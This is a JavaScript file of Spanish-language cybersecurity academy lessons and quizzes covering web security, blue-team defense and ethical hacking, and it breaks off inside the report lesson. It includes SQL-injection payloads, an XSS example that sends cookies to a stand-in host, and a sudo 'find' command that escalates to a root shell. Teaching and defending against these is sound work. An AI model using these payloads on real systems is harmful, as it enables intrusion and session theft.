// Contenido de la academia · niveles 4 a 7.
"use strict";
AcademyData.push({
  id: "m4", tier: 1, ord: 4, n: "04", t: "seguridad web", kana: "網站", ic: "lock",
  d: "owasp top 10, inyección, xss, control de acceso y sesiones",
  lessons: [
    {
      id: "w1", t: "el owasp top 10", min: 8,
      body: `**OWASP** es una fundación abierta que publica el **Top 10**: las categorías de riesgo más importantes en aplicaciones web, armadas con datos de millones de aplicaciones analizadas. La edición vigente es la de **2025**:

- **A01 Control de acceso roto**: ver o tocar lo que no te corresponde (cambiar un id en la URL). Ahora incluye SSRF.
- **A02 Configuración insegura**: paneles de admin abiertos, errores con detalles, contraseñas por defecto, buckets públicos.
- **A03 Fallas en la cadena de suministro**: librerías vulnerables o comprometidas, dependencias sin control. (Antes "componentes desactualizados".)
- **A04 Fallas criptográficas**: datos sin cifrar, algoritmos rotos, contraseñas mal guardadas.
- **A05 Inyección**: SQL, comandos del sistema, y también XSS.
- **A06 Diseño inseguro**: el problema está en la lógica (un cupón que se puede usar infinitas veces).
- **A07 Fallas de autenticación**: sin límite de intentos, sesiones que no vencen, sin MFA.
- **A08 Fallas de integridad de software o datos**: actualizaciones sin firma, deserialización insegura.
- **A09 Fallas de registro y alertas**: el ataque pasa y nadie se entera.
- **A10 Mal manejo de condiciones excepcionales** (nueva): errores que dejan el sistema en un estado inseguro o "fallan abiertos".

No es una lista de verificación completa: es una forma de priorizar. Para aprender a fondo con laboratorios gratis, la mejor referencia es la **Web Security Academy de PortSwigger**.

> El control de acceso roto lleva dos ediciones en el primer puesto: casi todas las aplicaciones analizadas tenían alguna variante.`,
      key: ["A01 control de acceso roto (1.º en 2021 y 2025)", "2025: entran cadena de suministro y manejo de errores", "es para priorizar, no una checklist"],
      quiz: [
        { q: "¿qué categoría ocupa el primer puesto del OWASP Top 10 2025?", o: ["inyección", "control de acceso roto", "fallas criptográficas", "xss"], a: 1, e: "control de acceso roto se mantiene primero, como en 2021." },
        { q: "un sistema muestra el error completo de la base de datos con rutas y versiones al fallar. ¿qué categoría es?", o: ["configuración insegura", "diseño inseguro", "cadena de suministro", "autenticación"], a: 0, e: "mostrar trazas y detalles internos en producción es un error de configuración que ayuda al atacante." },
        { q: "tu app usa una librería de npm que fue comprometida y ahora roba tokens. ¿categoría?", o: ["inyección", "fallas en la cadena de suministro", "registro y alertas", "criptografía"], a: 1, e: "es exactamente lo que agrega la categoría A03 de 2025: el riesgo de lo que incorporás de terceros." },
        { q: "un cupón de descuento se puede aplicar mil veces en el mismo pedido. eso es…", o: ["inyección sql", "diseño inseguro (lógica de negocio)", "xss", "tls débil"], a: 1, e: "no hay un bug técnico 'clásico': la regla de negocio no se pensó para el abuso." },
      ],
    },
    {
      id: "w2", t: "inyección sql", min: 9, lab: "login",
      body: `Una **inyección** pasa cuando datos del usuario terminan **interpretados como código**. El caso clásico es SQL.

Un login mal hecho arma la consulta pegando texto:
\`\`\`
consulta = "SELECT * FROM usuarios WHERE user='" + user + "' AND pass='" + pass + "'"
\`\`\`
Si en el usuario escribo **admin' -- ** la consulta queda:
\`\`\`
SELECT * FROM usuarios WHERE user='admin' -- ' AND pass='...'
\`\`\`
La comilla cierra el texto y **--** convierte el resto en comentario: el chequeo de contraseña desaparece. Otro clásico: **' OR '1'='1**, que hace la condición siempre verdadera.

Con inyección SQL se puede saltar logins, leer toda la base (UNION SELECT), modificarla y a veces ejecutar comandos en el servidor.

Cómo detectarla (con autorización): una comilla suelta que produce un error 500 o un mensaje de SQL es una pista fuerte.

**La defensa no es "filtrar comillas"**, es no mezclar código con datos:
\`\`\`
db.query("SELECT * FROM usuarios WHERE user = ? AND pass = ?", [user, hash])
\`\`\`
Las **consultas parametrizadas** (prepared statements) mandan los datos por separado: nunca se interpretan como SQL. Además: los ORM bien usados, un usuario de base con **mínimo privilegio** y nunca mostrar los errores de la base al público.

La misma idea vale para **inyección de comandos** (pasar texto del usuario a system() o exec()).`,
      key: ["datos interpretados como código", "' cierra · -- comenta el resto", "defensa: consultas parametrizadas"],
      quiz: [
        { q: "¿cuál es la defensa correcta contra la inyección SQL?", o: ["borrar las comillas del input", "consultas parametrizadas", "ocultar los errores", "usar https"], a: 1, e: "los filtros se saltean de mil formas. separar código y datos elimina el problema de raíz." },
        { q: "¿qué hace '--' en la consulta inyectada?", o: ["resta", "comenta el resto de la línea en SQL", "cierra la conexión", "nada"], a: 1, e: "todo lo que viene después se ignora, incluido el chequeo de contraseña." },
        { q: "probás poner una comilla ' en un buscador y aparece 'You have an error in your SQL syntax'. eso indica…", o: ["que la web está caída", "probable inyección SQL", "un error de tipeo tuyo", "que la base es segura"], a: 1, e: "tu comilla rompió la consulta: el input se está pegando dentro del SQL." },
        { q: "además de parametrizar, ¿qué limita el daño si igual hay una inyección?", o: ["que la app use un usuario de base con mínimos permisos", "cambiar el puerto de la base", "usar mayúsculas", "un captcha"], a: 0, e: "si el usuario de la app no puede borrar tablas ni leer otras bases, el atacante tampoco." },
      ],
    },
    {
      id: "w3", t: "xss: código en el navegador de otro", min: 8,
      body: `**Cross-site scripting (XSS)** es una inyección donde el "código" es **JavaScript que corre en el navegador de otra persona**, dentro de tu sitio.

Si un comentario se muestra tal cual y alguien escribe:
\`\`\`
<script>fetch('https://malo.com/?c=' + document.cookie)</script>
\`\`\`
cada visitante ejecuta ese código con la sesión que tiene abierta en tu sitio.

Tipos:
- **Reflejado**: el código viaja en la URL (?buscar=<script>…) y la página lo devuelve. Se usa mandando el link a la víctima.
- **Almacenado**: queda guardado (comentarios, perfil, nombre de producto) y afecta a todos los que lo ven. Es el más grave.
- **DOM**: el propio JavaScript de la página toma algo de la URL y lo mete en el HTML con innerHTML.

Qué puede hacer: robar sesiones, hacer acciones como la víctima, mostrar un login falso dentro del sitio real, registrar teclas.

Defensas:
- **Codificar la salida** según el contexto (en HTML, < se vuelve &lt;). Los frameworks modernos (React, Vue, Angular) lo hacen solos… salvo que uses dangerouslySetInnerHTML o v-html.
- En JavaScript propio: **textContent** en vez de innerHTML.
- **Content-Security-Policy**: prohíbe scripts en línea y de dominios no autorizados.
- Cookies de sesión con **HttpOnly**: el JavaScript no puede leerlas.`,
      key: ["js del atacante en el navegador de la víctima", "almacenado > reflejado", "codificar salida · CSP · HttpOnly"],
      quiz: [
        { q: "un atacante deja <script> en la descripción de un producto y se ejecuta a todos los compradores. ¿qué XSS es?", o: ["reflejado", "almacenado", "DOM", "sql"], a: 1, e: "queda guardado en el servidor y afecta a todos los que cargan esa página." },
        { q: "¿qué flag de cookie impide que un XSS la lea con document.cookie?", o: ["Secure", "HttpOnly", "SameSite", "Path"], a: 1, e: "HttpOnly oculta la cookie al JavaScript. Secure solo la manda por https." },
        { q: "en tu JS escribís elemento.innerHTML = nombreDelUsuario. ¿qué conviene usar?", o: ["eval", "elemento.textContent", "document.write", "está bien así"], a: 1, e: "textContent inserta texto, nunca HTML: el navegador no ejecuta nada." },
        { q: "¿qué cabecera puede bloquear scripts en línea aunque haya un XSS?", o: ["Content-Security-Policy", "Server", "Cache-Control", "Accept"], a: 0, e: "una CSP sin 'unsafe-inline' hace que un <script> inyectado no se ejecute." },
      ],
    },
    {
      id: "w4", t: "control de acceso roto e idor", min: 8, lab: "idor",
      body: `**Autenticación** es probar quién sos. **Autorización** es decidir qué podés hacer. La mayoría de las fallas graves están en la segunda.

Un **IDOR** (referencia directa insegura a objetos) es el caso más común:
\`\`\`
GET /api/facturas?id=1043     → tu factura
GET /api/facturas?id=1042     → ¿la de otro cliente?
\`\`\`
Si el servidor solo verifica que estés logueado, pero **no que esa factura sea tuya**, cambiando un número ves datos de todos. Pasó con bancos, apps de salud y sistemas de gobierno.

Otras variantes:
- Ocultar el botón "admin" en la interfaz, pero dejar /admin accesible.
- Confiar en un campo que manda el cliente: role=user → role=admin, precio=100 → precio=1.
- Subir de privilegio cambiando un método: GET está protegido, pero DELETE no.

Cómo se arregla:
- **Cada pedido** se verifica en el servidor: ¿este usuario puede hacer esta acción sobre este objeto? Nunca alcanza con "está logueado".
- **Denegar por defecto**: si no hay una regla que lo permita, no se permite.
- Los ids difíciles de adivinar (UUID) ayudan, pero **no reemplazan** el chequeo.
- Registrar y alertar cuando un usuario pide muchos ids que no son suyos.

> En los sistemas que hacés para clientes, probá esto siempre: entrá con dos usuarios y tratá de ver lo del otro.`,
      key: ["autenticación ≠ autorización", "idor: cambiar el id y ver lo ajeno", "verificar dueño en cada pedido, denegar por defecto"],
      quiz: [
        { q: "cambiás /pedidos/551 por /pedidos/550 y ves el pedido de otra persona. ¿qué falla es?", o: ["xss", "idor (control de acceso roto)", "inyección sql", "csrf"], a: 1, e: "el servidor no verifica que el objeto pedido sea del usuario." },
        { q: "¿alcanza con usar UUIDs en vez de números para arreglar un IDOR?", o: ["sí, nadie los adivina", "no: ayuda, pero el servidor igual tiene que verificar el permiso", "sí, si son largos", "solo en APIs"], a: 1, e: "los ids se filtran (links compartidos, logs, otras respuestas). el chequeo de autorización es lo que protege." },
        { q: "la app manda en el formulario un campo oculto 'precio=4500'. ¿qué riesgo hay?", o: ["ninguno, está oculto", "el usuario puede modificarlo: el servidor no debe confiar en él", "es más lento", "rompe el https"], a: 1, e: "todo lo que viene del cliente se puede cambiar. el precio tiene que salir de la base, del lado del servidor." },
        { q: "autenticación es… y autorización es…", o: ["lo mismo", "probar quién sos · decidir qué podés hacer", "la contraseña · el usuario", "el login · el logout"], a: 1, e: "podés estar perfectamente autenticado y aun así no tener permiso para algo." },
      ],
    },
    {
      id: "w5", t: "sesiones, cookies y csrf", min: 8,
      body: `HTTP no recuerda nada entre pedidos. Para saber que sos vos, el servidor te da un **identificador de sesión** (en una cookie) o un **token** (por ejemplo un JWT) que el navegador manda en cada pedido. Quien tenga ese valor **es vos**.

Cookies bien configuradas:
- **Secure**: solo viaja por https.
- **HttpOnly**: el JavaScript no la puede leer.
- **SameSite=Lax** o **Strict**: no se manda en pedidos que vienen de otros sitios.

**CSRF** (falsificación de pedidos entre sitios): estás logueado en tu banco; visitás una página maliciosa que tiene un formulario oculto que hace POST a banco.com/transferir. Tu navegador agrega tu cookie sola, y el banco cree que lo pediste vos. Defensas: **SameSite**, un **token anti-CSRF** impredecible en cada formulario y pedir confirmación (o la contraseña) para acciones críticas.

**JWT**: tres partes en base64 separadas por puntos (cabecera.datos.firma). Los datos **no están cifrados**, solo firmados. Errores clásicos:
- aceptar **alg: none** (sin firma),
- firmar con un secreto débil que se puede adivinar con un diccionario,
- no verificar el vencimiento (exp),
- guardar datos sensibles adentro.

Buenas prácticas de sesión: regenerar el id al iniciar sesión, vencimiento por inactividad, cerrar sesión de verdad en el servidor y limitar los intentos de login.`,
      key: ["cookie de sesión = vos", "Secure · HttpOnly · SameSite", "jwt: firmado, no cifrado"],
      quiz: [
        { q: "¿qué atributo de cookie ayuda más contra CSRF?", o: ["HttpOnly", "SameSite", "Secure", "Max-Age"], a: 1, e: "SameSite evita que el navegador mande la cookie en pedidos iniciados desde otros sitios." },
        { q: "decodificás un JWT y ves {\"user\":\"ana\",\"rol\":\"admin\"}. ¿eso significa que…", o: ["está cifrado y no se puede leer", "cualquiera puede leer el contenido; la firma evita que se modifique sin el secreto", "podés cambiar rol sin problemas", "es un error"], a: 1, e: "el contenido es base64. lo que protege es la firma, siempre que el servidor la verifique bien." },
        { q: "un servidor acepta JWT con 'alg': 'none'. ¿qué permite?", o: ["nada", "fabricar tokens sin firma con los datos que quieras", "solo leer", "cifrar mejor"], a: 1, e: "si no se exige firma, cualquiera arma un token diciendo que es admin." },
        { q: "¿por qué se regenera el id de sesión al iniciar sesión?", o: ["por velocidad", "para evitar que un id fijado antes por el atacante quede válido (session fixation)", "para cambiar la contraseña", "por estética"], a: 1, e: "si el id de antes del login sigue sirviendo, alguien que lo plantó puede usar tu sesión autenticada." },
      ],
    },
  ],
});

AcademyData.push({
  id: "m5", tier: 1, ord: 5, n: "05", t: "defensa · blue team", kana: "防御", ic: "shield",
  d: "logs, detección, hardening y respuesta a incidentes",
  lessons: [
    {
      id: "b1", t: "leer logs como un analista", min: 9, lab: "fuerza",
      body: `Los **logs** son la memoria de un sistema. Sin logs no hay forma de saber qué pasó.

En linux, los accesos están en **/var/log/auth.log** (o se consultan con journalctl):
\`\`\`
Dec 10 03:14:07 web sshd[2210]: Failed password for root from 45.137.21.9 port 51234 ssh2
Dec 10 03:14:09 web sshd[2212]: Failed password for invalid user admin from 45.137.21.9 port 51240 ssh2
Dec 10 03:20:51 web sshd[2290]: Accepted password for deploy from 45.137.21.9 port 52011 ssh2
\`\`\`
Cientos de **Failed** desde una IP seguidos de un **Accepted** = una **fuerza bruta que funcionó**. Esa cuenta está comprometida.

En **Windows**, el Visor de eventos (registro Seguridad) tiene identificadores clave:
- **4624** inicio de sesión correcto · **4625** fallido
- **4688** se creó un proceso (con línea de comando, si está activado)
- **4720** se creó un usuario · **4732** se agregó a un grupo (¿Administradores?)
- **1102** se borró el registro de auditoría (mala señal)

Técnicas de análisis:
- **Contar y ordenar**: qué IP, qué usuario, qué hora aparecen más (awk | sort | uniq -c | sort -nr).
- **Línea de tiempo**: ordenar todo por hora y leer la historia.
- **Lo raro**: logins a las 3 AM, desde otro país, un usuario que nunca entró por SSH.

Un **SIEM** junta los logs de todos los equipos en un lugar, los correlaciona y alerta. Los atacantes borran logs locales; por eso conviene mandarlos a otro lado apenas se generan.`,
      key: ["muchos Failed + un Accepted = cuenta comprometida", "4624/4625/4688/4720/1102", "contar, ordenar, línea de tiempo"],
      quiz: [
        { q: "en auth.log ves 800 'Failed password' de una IP y después 'Accepted password for deploy' de la misma IP. ¿qué concluís?", o: ["el usuario se olvidó la clave", "una fuerza bruta logró entrar: la cuenta deploy está comprometida", "es normal", "el servidor está caído"], a: 1, e: "hay que tratarlo como incidente: bloquear la IP, cambiar la clave, revisar qué hizo deploy después." },
        { q: "en Windows, ¿qué id de evento indica un inicio de sesión fallido?", o: ["4624", "4625", "4688", "1102"], a: 1, e: "4625 = fallido. 4624 = correcto." },
        { q: "aparece el evento 1102 en un servidor a las 4 AM. ¿qué significa y por qué preocupa?", o: ["un reinicio", "alguien borró el registro de auditoría: típico para tapar rastros", "una actualización", "un backup"], a: 1, e: "limpiar los logs es una técnica de evasión. por eso se envían a un sistema central." },
        { q: "¿para qué sirve un SIEM?", o: ["es un antivirus", "centraliza y correlaciona logs de muchos equipos y genera alertas", "es un firewall", "cifra discos"], a: 1, e: "permite ver patrones que en un solo equipo no se ven y conserva los logs aunque los borren localmente." },
      ],
    },
    {
      id: "b2", t: "detección e indicadores", min: 8,
      body: `Detectar es decidir, entre millones de eventos normales, cuáles son un ataque.

**Indicadores de compromiso (IoC)**: rastros concretos de algo malo conocido.
- **hashes** de archivos maliciosos,
- **IPs y dominios** de servidores de control (C2),
- nombres de archivos, claves de registro, mutex.

Son fáciles de buscar pero **frágiles**: el atacante cambia un byte y el hash cambia. Por eso se habla de la **pirámide del dolor**: bloquear un hash le cuesta poco al atacante; detectar su **comportamiento** (técnicas, TTP) le obliga a cambiar su forma de trabajar.

**MITRE ATT&CK** es un catálogo público de técnicas reales de atacantes, ordenadas por táctica: acceso inicial, ejecución, persistencia, escalada de privilegios, evasión, acceso a credenciales, descubrimiento, movimiento lateral, recolección, exfiltración, impacto. Sirve para preguntarte "¿veo esto si pasa?".

Ejemplos de detección por comportamiento:
- Word que lanza PowerShell.
- Un proceso que lee la memoria de lsass (robo de credenciales en Windows).
- Un programa nuevo que se conecta a un país o una red con la que nunca habló (lo que hace la vigilancia de red de Apex).
- Un usuario que se agrega a Administradores fuera de horario.

Formatos para compartir reglas: **Sigma** (detecciones sobre logs) y **YARA** (patrones dentro de archivos).

**Falsos positivos**: una alerta que salta por todo deja de mirarse. Una buena detección es **específica** y tiene contexto para decidir rápido.`,
      key: ["ioc: hash, ip, dominio (frágiles)", "comportamiento/TTP: más difícil de evadir", "mitre att&ck = mapa de técnicas"],
      quiz: [
        { q: "¿cuál de estos indicadores es más fácil de cambiar para el atacante?", o: ["el hash del archivo", "su técnica para robar credenciales", "su forma de moverse por la red", "sus objetivos"], a: 0, e: "recompilar o agregar un byte cambia el hash. cambiar de técnica cuesta mucho más." },
        { q: "¿qué es MITRE ATT&CK?", o: ["un antivirus", "un catálogo de tácticas y técnicas reales de atacantes", "una ley", "un tipo de malware"], a: 1, e: "es la referencia común para describir, detectar y medir cobertura de ataques." },
        { q: "un documento de Word abre PowerShell con un comando en base64. ¿qué tipo de detección lo atrapa?", o: ["por hash", "por comportamiento (proceso padre/hijo inusual)", "por dominio", "ninguna"], a: 1, e: "Word casi nunca necesita lanzar PowerShell: es un patrón sospechoso aunque el archivo sea nuevo." },
        { q: "¿para qué se usan las reglas YARA?", o: ["para buscar patrones dentro de archivos (identificar malware)", "para configurar firewalls", "para cifrar", "para escanear puertos"], a: 0, e: "describen cadenas y estructuras que caracterizan a una familia de malware." },
      ],
    },
    {
      id: "b3", t: "hardening: cerrar puertas", min: 7,
      body: `**Hardening** (endurecer) es reducir la **superficie de ataque**: cuantas menos cosas expuestas y menos permisos, menos formas de entrar.

Principios:
- **Mínimo privilegio**: cada usuario, servicio y aplicación con lo justo. La app web no necesita ser root ni administrador de la base.
- **Denegar por defecto**: el firewall bloquea todo lo entrante y se abren solo los puertos necesarios.
- **Defensa en profundidad**: varias capas; si una falla, otra frena.
- **Menos es más**: desinstalar lo que no se usa, apagar servicios innecesarios.

Lista práctica para un servidor:
- Actualizaciones automáticas de seguridad.
- SSH: sin login de root, con **claves** en vez de contraseñas, y fail2ban o similar contra fuerza bruta.
- Firewall: solo 22 (si hace falta, mejor restringido a tu IP o detrás de una VPN), 80 y 443.
- Bases de datos escuchando en **127.0.0.1**, no en 0.0.0.0.
- MFA en paneles y cuentas de nube.
- Backups probados y logs enviados afuera.

En Windows: cuentas sin admin para el día a día, BitLocker, SMB1 apagado, RDP cerrado a internet, macros de Office bloqueadas, Defender y el firewall activos (lo que revisa el escudo de Apex).

Las guías de referencia son los **CIS Benchmarks**: configuraciones recomendadas para cada sistema operativo y servicio.

**Segmentación**: separar la red (cámaras, invitados, servidores, oficina) para que un equipo comprometido no vea todo.`,
      key: ["mínimo privilegio · denegar por defecto · capas", "ssh con claves, sin root", "db en 127.0.0.1"],
      quiz: [
        { q: "tu base de datos MySQL escucha en 0.0.0.0:3306 y la usa solo la app del mismo servidor. ¿qué conviene?", o: ["dejarla así", "hacerla escuchar en 127.0.0.1", "cambiar el puerto a 3307", "ponerle otra contraseña"], a: 1, e: "si solo la usa la app local, no tiene por qué estar expuesta a la red." },
        { q: "¿qué significa 'denegar por defecto' en un firewall?", o: ["bloquear todo y permitir solo lo necesario", "permitir todo y bloquear lo malo", "apagarlo de noche", "bloquear solo un país"], a: 0, e: "es más seguro enumerar lo permitido que intentar enumerar todo lo malo." },
        { q: "¿cuál es la mejor configuración para ssh en un servidor?", o: ["root con contraseña larga", "usuario normal con clave pública, sin login de root, con límite de intentos", "puerto 2222 y listo", "sin contraseña"], a: 1, e: "cambiar el puerto reduce ruido pero no es seguridad. las claves y no exponer root sí." },
        { q: "¿qué es la segmentación de red?", o: ["dividir la red para que un equipo comprometido no alcance todo", "usar cables más cortos", "tener dos routers iguales", "comprimir paquetes"], a: 0, e: "una cámara IP hackeada no debería poder hablar con el servidor de facturación." },
      ],
    },
    {
      id: "b4", t: "respuesta a incidentes", min: 8, lab: "minero",
      body: `Un **incidente** no es "si pasa", es "cuando pasa". Lo que cambia el resultado es tener un plan.

El modelo clásico (NIST SP 800-61 rev. 2, todavía muy usado) tiene cuatro fases:
1. **Preparación**: contactos, herramientas, backups, logs, quién decide qué.
2. **Detección y análisis**: confirmar que es real, entender alcance y gravedad.
3. **Contención, erradicación y recuperación**: frenar la propagación (aislar el equipo, bloquear la IP, deshabilitar la cuenta), eliminar la causa (malware, persistencia, la vulnerabilidad) y volver a operar con monitoreo.
4. **Actividad posterior**: lecciones aprendidas, qué cambiar para que no se repita.

En abril de 2025, NIST publicó la **revisión 3**, que reemplaza ese ciclo por las seis funciones del **CSF 2.0** (gobernar, identificar, proteger, detectar, responder, recuperar), integrando la respuesta a incidentes con la gestión de riesgo de toda la organización. Las fases de arriba siguen siendo la forma práctica de pensar el momento del incidente.

Reglas de oro:
- **No apagues de una** el equipo si podés aislarlo de la red: la memoria tiene evidencia.
- **Contener antes de limpiar**, pero no avises al atacante con movimientos ruidosos si todavía no sabés el alcance.
- **Persistencia**: matar el proceso no alcanza. Buscá cron, servicios, claves de registro, usuarios nuevos, claves SSH agregadas.
- **Documentá todo** con hora: qué viste, qué hiciste.
- Guardá los **IoC** (hashes, IPs, dominios) para buscarlos en el resto de los equipos.

> En el laboratorio de esta lección vas a responder a un minero de criptomonedas: encontrarlo, frenarlo, quitar su persistencia y guardar su huella.`,
      key: ["preparar · detectar · contener/erradicar/recuperar · aprender", "aislar antes que apagar", "sin quitar la persistencia vuelve"],
      quiz: [
        { q: "detectás malware en una PC. ¿qué es lo primero recomendable?", o: ["formatear ya", "aislarla de la red conservando el estado", "apagarla y tirarla", "avisar en redes sociales"], a: 1, e: "aislar frena la propagación y preserva la evidencia en memoria." },
        { q: "matás un proceso malicioso y a los minutos vuelve. ¿en qué fase quedó trabajo incompleto?", o: ["preparación", "erradicación (faltó quitar la persistencia)", "lecciones aprendidas", "detección"], a: 1, e: "algo lo relanza: una tarea programada, un servicio o una clave de inicio." },
        { q: "¿qué cambia la revisión 3 de NIST SP 800-61 (2025)?", o: ["prohíbe los backups", "alinea la respuesta a incidentes con las funciones del CSF 2.0", "elimina la fase de detección", "solo aplica a bancos"], a: 1, e: "integra la respuesta con gobernar, identificar, proteger, detectar, responder y recuperar." },
        { q: "¿por qué guardar los IoC de un incidente?", o: ["por coleccionismo", "para buscar si el mismo ataque está en otros equipos y bloquearlo", "porque lo pide windows", "no sirven"], a: 1, e: "el atacante rara vez toca un solo equipo. los indicadores permiten barrer el resto." },
      ],
    },
  ],
});

AcademyData.push({
  id: "m6", tier: 2, ord: 1, n: "06", t: "hacking ético", kana: "攻撃", ic: "bug",
  d: "metodología, reconocimiento, escalada de privilegios e informe: pensar como atacante para defender",
  lessons: [
    {
      id: "h1", t: "ética, ley y metodología", min: 8,
      body: `Un **pentest** (prueba de penetración) es un ataque **autorizado** para encontrar fallas antes que los delincuentes. La diferencia entre un pentester y un delincuente no es la técnica: es el **permiso**.

Antes de tocar nada:
- **Autorización por escrito** de quien realmente puede darla (el dueño del sistema, no un empleado cualquiera).
- **Alcance**: qué IPs, dominios y aplicaciones sí, cuáles no, en qué horario, qué técnicas están prohibidas (denegación de servicio, ingeniería social).
- **Reglas de contacto**: a quién avisar si encontrás algo crítico o rompés algo.

En Argentina, la **Ley 26.388** (2008) incorporó los delitos informáticos al Código Penal; por ejemplo, el **artículo 153 bis** castiga el acceso sin autorización a un sistema o dato informático de acceso restringido. "Solo estaba probando" no es defensa.

Metodología típica:
1. **Reconocimiento**: qué existe (dominios, IPs, personas, tecnologías).
2. **Escaneo y enumeración**: puertos, servicios, versiones, usuarios, directorios.
3. **Explotación**: aprovechar una falla para obtener acceso.
4. **Post-explotación**: escalar privilegios, moverse lateralmente, demostrar impacto (sin dañar).
5. **Informe**: lo más importante para el cliente.

Dónde practicar legalmente: estos laboratorios, **TryHackMe**, **Hack The Box**, **PortSwigger Web Security Academy**, **OverTheWire** (wargames de linux) y CTFs. Y los **programas de bug bounty**, que autorizan públicamente a probar ciertos sistemas bajo reglas claras.`,
      key: ["sin permiso escrito no hay pentest", "alcance claro", "recon → enumeración → explotación → post → informe"],
      quiz: [
        { q: "un amigo que trabaja en una empresa te dice 'probá nuestra web, no pasa nada'. ¿alcanza?", o: ["sí", "no: necesitás autorización escrita de quien tiene autoridad sobre el sistema y un alcance definido", "sí si es de noche", "sí si no rompés nada"], a: 1, e: "un empleado no puede autorizar por la empresa. sin autorización formal podés cometer un delito." },
        { q: "¿qué artículo del Código Penal argentino castiga el acceso indebido a un sistema informático?", o: ["153 bis", "79", "172", "ninguno"], a: 0, e: "lo incorporó la ley 26.388 de 2008." },
        { q: "¿cuál es la fase que más le importa al cliente?", o: ["explotación", "el informe con hallazgos y cómo arreglarlos", "el escaneo", "la post-explotación"], a: 1, e: "el valor del pentest está en lo que el cliente puede corregir." },
        { q: "¿dónde podés practicar explotación de forma legal?", o: ["en la web de un banco", "en plataformas de laboratorio y CTF, o en programas de bug bounty dentro de sus reglas", "en el wifi del vecino", "en cualquier IP al azar"], a: 1, e: "son entornos hechos para eso, con permiso explícito." },
      ],
    },
    {
      id: "h2", t: "reconocimiento y enumeración", min: 8,
      body: `"Dame seis horas para cortar un árbol y pasaré las cuatro primeras afilando el hacha." En un pentest, el reconocimiento es el hacha.

**Pasivo** (sin tocar los sistemas del objetivo):
- **whois** y DNS: registros MX, TXT, NS cuentan proveedores.
- **Transparencia de certificados** (crt.sh): cada certificado emitido es público, y ahí aparecen subdominios olvidados (dev., staging., vpn.).
- Buscadores, LinkedIn (nombres → formato de correo), repositorios de código públicos (claves filtradas), archivos con metadatos.
- Motores como Shodan, que ya escanearon internet.

**Activo** (interactuando con el objetivo, dentro del alcance):
- **nmap**: equipos, puertos, versiones.
- **Enumerar directorios web** con listas de palabras (gobuster, ffuf): /admin, /backup, /.git.
- **Revisar** robots.txt, sitemap.xml, comentarios en el HTML, archivos JavaScript (rutas de API, claves).
- Enumerar usuarios (mensajes de error distintos para "usuario no existe" y "clave incorrecta").

Con cada versión encontrada se busca en bases de **CVE** (vulnerabilidades públicas con número, ej. CVE-2021-44228, Log4Shell) y se mira la gravedad con **CVSS**.

Lo que más se encuentra en la práctica no es un exploit sofisticado: son **backups expuestos**, **credenciales en archivos** de configuración, **paneles sin contraseña** y **software viejo**.`,
      key: ["pasivo: dns, crt.sh, osint · activo: nmap, directorios", "robots.txt, .git, backups", "versión → cve"],
      quiz: [
        { q: "¿qué fuente pública muestra subdominios a partir de los certificados emitidos?", o: ["whois", "crt.sh (certificate transparency)", "robots.txt", "ping"], a: 1, e: "todas las CA publican los certificados en registros de transparencia consultables." },
        { q: "encontrás https://empresa.com/.git/ accesible. ¿qué riesgo implica?", o: ["ninguno", "se puede descargar el código fuente y su historial, a veces con claves", "solo afecta a git", "que la web sea lenta"], a: 1, e: "un repositorio expuesto filtra código, configuración y secretos que alguna vez se subieron." },
        { q: "el login responde 'usuario inexistente' o 'contraseña incorrecta' según el caso. ¿qué permite?", o: ["nada", "enumerar qué usuarios existen", "entrar sin clave", "ver la base"], a: 1, e: "por eso los mensajes deben ser genéricos: 'usuario o contraseña incorrectos'." },
        { q: "¿qué es un CVE?", o: ["un antivirus", "un identificador público de una vulnerabilidad conocida", "un tipo de cifrado", "una ley"], a: 1, e: "ej: CVE-2021-44228 (Log4Shell). permite buscar detalles, parches y exploits." },
      ],
    },
    {
      id: "h3", t: "escalada de privilegios en linux", min: 10, lab: "maquina",
      body: `Entraste como un usuario común. El objetivo ahora es **root**. Casi nunca es un exploit de kernel: es una **mala configuración**.

Lista de revisión (lo que hacen scripts como linpeas):
\`\`\`
sudo -l                                   # ¿qué puedo correr como root?
find / -perm -4000 -type f 2>/dev/null    # programas SUID
cat /etc/crontab; ls -la /etc/cron.*      # tareas de root que pueda modificar
grep -ri "password" /var/www /opt 2>/dev/null
ls -la /home/*/ ; cat ~/.bash_history
\`\`\`

Las vías más comunes:
- **sudo mal configurado**: sudo -l dice que podés correr como root un programa que permite **ejecutar otros** (find, vim, less, awk, python, tar…). Ejemplo con find:
\`\`\`
sudo find . -exec /bin/sh \\;
\`\`\`
find ejecuta /bin/sh como root… y tenés una shell de root. El sitio **GTFOBins** documenta cómo cada binario común puede abusarse así.
- **SUID** en un binario de ese tipo: mismo efecto sin sudo.
- **Credenciales** en configs, backups o historial que sirven para root o para otro usuario.
- **Cron** de root que ejecuta un script que vos podés editar.
- **Kernel** viejo con exploit público (último recurso: puede colgar el equipo).

Para defender:
- En sudoers, nunca des programas que permitan escapar a una shell; si hace falta, un script fijo que no reciba argumentos.
- Revisar periódicamente los SUID.
- Sin contraseñas en archivos; los scripts de root, solo editables por root.`,
      key: ["sudo -l primero", "find/vim/less/python con sudo = root (gtfobins)", "creds en archivos · cron editable · suid"],
      quiz: [
        { q: "sudo -l muestra '(root) NOPASSWD: /usr/bin/vim'. ¿qué implica?", o: ["solo podés editar archivos", "podés obtener una shell de root desde vim", "nada grave", "que vim está roto"], a: 1, e: "vim puede ejecutar comandos (:!sh). corriendo como root, esa shell es de root." },
        { q: "¿qué hace find / -perm -4000 -type f 2>/dev/null ?", o: ["borra archivos", "lista los archivos con bit SUID", "busca contraseñas", "cambia permisos"], a: 1, e: "-perm -4000 = tiene el bit SUID. el 2>/dev/null oculta los 'permiso denegado'." },
        { q: "un script que root ejecuta por cron cada minuto tiene permisos 777. ¿qué podés hacer?", o: ["nada", "editarlo para que ejecute lo que quieras como root", "solo leerlo", "borrar cron"], a: 1, e: "cualquiera puede escribirlo, y root lo ejecuta: es una escalada directa." },
        { q: "¿qué es GTFOBins?", o: ["un antivirus", "una referencia de cómo abusar binarios comunes de unix (sudo, suid, shells)", "un exploit de kernel", "una distro"], a: 1, e: "lo usan atacantes y defensores para revisar qué permisos son peligrosos." },
      ],
    },
    {
      id: "h4", t: "el informe y el cvss", min: 7,
      body: `Un pentest sin un buen informe es un ataque gratis. El cliente necesita entender **qué encontraste, qué tan grave es y cómo arreglarlo**.

Estructura:
1. **Resumen ejecutivo** (1 página, sin tecnicismos): riesgo general, lo más grave, recomendaciones principales.
2. **Alcance y metodología**: qué se probó, cuándo, cómo, qué quedó afuera.
3. **Hallazgos**, cada uno con:
   - título claro ("Acceso a facturas de otros clientes cambiando el id"),
